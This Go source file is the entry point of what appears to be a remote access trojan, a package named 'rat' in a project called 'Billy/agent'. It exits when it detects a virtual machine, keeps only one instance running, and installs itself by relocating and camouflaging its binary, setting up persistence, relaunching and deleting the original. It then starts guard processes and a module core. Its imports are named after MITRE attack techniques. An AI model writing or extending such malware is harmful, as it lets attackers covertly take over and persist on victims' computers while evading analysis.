package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/MITRE/virtualization"
	"Billy/agent/internal/dependencies"
	"Billy/agent/internal/logger"
	"Billy/agent/internal/modcore"
	"context"
	"fmt"
	"log/slog"
	"os"
	"time"
)

func Run() {
	logger.Setup()

	if !virtualization.New().Check() {
		os.Exit(0)
	}

	lockFile, acquired := acquireSingleInstance()
	if !acquired {
		slog.Info("[!] Another instance detected, exiting")
		os.Exit(0)
	}
	defer lockFile.Close()

	if !persistence.New().CheckExists() {
		if err := selfInstalling(); err != nil {
			slog.Error("self installation failed", slog.Any("error", err))
		}
		os.Exit(0)
	}

	defer func() {
		if r := recover(); r != nil {
			slog.Error("panic recovered", slog.Any("panic", r))
		}
	}()

	deps, err := dependencies.NewDependencies()
	if err != nil {
		slog.Error("failed to initialize dependencies", slog.Any("error", err))
		os.Exit(0)
	}

	defer deps.Close()

	guardprocesses.New().BackgroundTasks()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	modCoreService := modcore.New(deps)

	start := time.Now()
	slog.Info("Starting ModCore subsystem...")
	if err := modCoreService.Start(ctx); err != nil {
		slog.Error("critical error in ModCore", slog.Any("error", err), slog.Duration("uptime", time.Since(start)))
	}
}

func selfInstalling() error {
	originalPath, err := os.Executable()
	if err != nil {
		return fmt.Errorf("cannot resolve self path: %w", err)
	}

	masq := masquerading.New()

	newPath, err := masq.Relocate()
	if err != nil {
		return err
	}

	if err := masq.Camouflage(newPath); err != nil {
		slog.Warn(fmt.Sprintf("camouflage failed: %v", err))
	}

	if err := persistence.New().Setup(); err != nil {
		return err
	}

	if err := relaunch(newPath); err != nil {
		return err
	}

	return cleanupOriginal(originalPath)
}
